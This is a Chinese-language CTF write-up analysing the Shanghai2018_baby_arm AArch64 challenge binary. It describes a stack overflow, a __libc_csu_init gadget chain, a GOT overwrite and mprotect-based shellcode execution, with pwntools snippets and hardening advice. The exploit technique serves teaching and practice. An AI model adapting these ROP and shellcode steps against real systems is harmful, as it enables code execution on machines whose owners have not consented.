# Shanghai2018_baby_arm 漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标文件 | pwn |
| 架构 | ARM 64-bit / AArch64 (Little Endian) |
| 链接方式 | 动态链接 |
| 符号信息 | stripped (无符号表) |
| 漏洞数量 | 3 |
| 严重等级 | Critical |

## 2. 漏洞统计

| 等级 | 数量 | 类型 |
|------|------|------|
| Critical | 2 | 栈溢出, 代码执行 |
| High | 1 | 任意地址写 |

## 3. 漏洞详情

### [C-01] 栈缓冲区溢出漏洞

**位置**: Name输入函数

**危险函数**: `read`

**触发条件**:
1. 第一次输入发送shellcode
2. 第二次输入发送溢出payload

**漏洞原理**:
- Name输入未检查长度
- 可覆盖栈上返回地址
- 结合mprotect实现代码执行

**影响**: 可控制程序执行流，执行任意代码

**偏移**: 72 字节

### [C-02] 代码执行漏洞

**位置**: mprotect调用链

**危险函数**: `mprotect`

**触发条件**: 利用ROP调用mprotect使内存可执行

**漏洞原理**:
- 程序包含mprotect函数
- 可通过ROP调用修改内存权限
- 使栈区域可执行后跳转到shellcode

**影响**: 执行任意shellcode，获取shell

### [H-01] 任意地址写漏洞

**位置**: CSU gadget利用链

**危险函数**: `read`

**触发条件**: 利用栈溢出构造CSU gadget链

**漏洞原理**:
- `__libc_csu_init` 函数提供通用gadget
- 可控制x0-x2参数
- 可调用任意函数并传递参数

**影响**: 可修改GOT表，实现任意函数调用

## 4. 利用分析

### 攻击链

```
注入shellcode → 栈溢出 → 修改GOT → mprotect → 执行shellcode
```

### CSU Gadget原理

ARM64的 `__libc_csu_init` 函数提供了强大的gadget:

```asm
0x4008CC: ldr x3, [x21, x19*8]
          add x3, x3, x20
          blr x3          ; 调用目标函数

0x4008AC: ldr x0, [x22, x23*8]  ; x0 = 参数1
          ldr x1, [x24, x25*8]    ; x1 = 参数2
          ldr x2, [x26, x27*8]    ; x2 = 参数3
```

通过控制x19-x27寄存器，可以:
1. 调用任意函数 (x19, x20, x21控制)
2. 传递任意参数 (x22-x27控制)

### 利用步骤

**Step 1: 注入shellcode**

```python
sc = asm(shellcraft.execve("/bin/sh"))
io.sendafter("Name:", padding * 0x10 + sc)
```

**Step 2: 修改GOT表**

```python
# 调用read(0, got_addr, 8)
payload = cyclic(72) + csu_rop(read_got, 0, target_got, 8)
io.send(payload)
io.send(p64(mprotect_plt))  # 写入mprotect地址
```

**Step 3: 调用mprotect**

```python
# mprotect(stack_addr, 0x1000, 7)
payload = cyclic(72) + csu_rop(target_got, 0x411000, 0x1000, 7)
io.send(payload)
```

**Step 4: 执行shellcode**

跳转到shellcode地址获取shell。

### 关键Gadgets

| Gadget | 地址 | 用途 |
|--------|------|------|
| CSU gadget | 0x4008CC | 控制函数调用和参数 |
| CSU参数设置 | 0x4008AC | 设置x0-x2参数 |
| mprotect PLT | - | 修改内存权限 |

## 5. 修复建议

1. **输入长度检查**: 限制Name输入长度
   ```c
   #define NAME_SIZE 64
   read(fd, name_buf, NAME_SIZE);
   ```

2. **NX保护**: 确保栈不可执行
   ```bash
   # 检查GNU_STACK标志
   readelf -l ./pwn | grep GNU_STACK
   ```

3. **ASLR**: 启用地址空间布局随机化
   ```bash
   echo 2 > /proc/sys/kernel/randomize_va_space
   ```

4. **RELRO**: 启用完整RELRO保护GOT表
   ```bash
   gcc -Wl,-z,relro,-z,now
   ```

## 6. 利用脚本

详见: `arm/Shanghai2018_baby_arm/solve.py`

## 7. 参考资料

- [ARM64汇编](https://modexp.wordpress.com/2018/10/26/arm64-assembly/)
- [CSU Gadget利用](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/)
- [mprotect利用](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/#ret2dll-hijack)
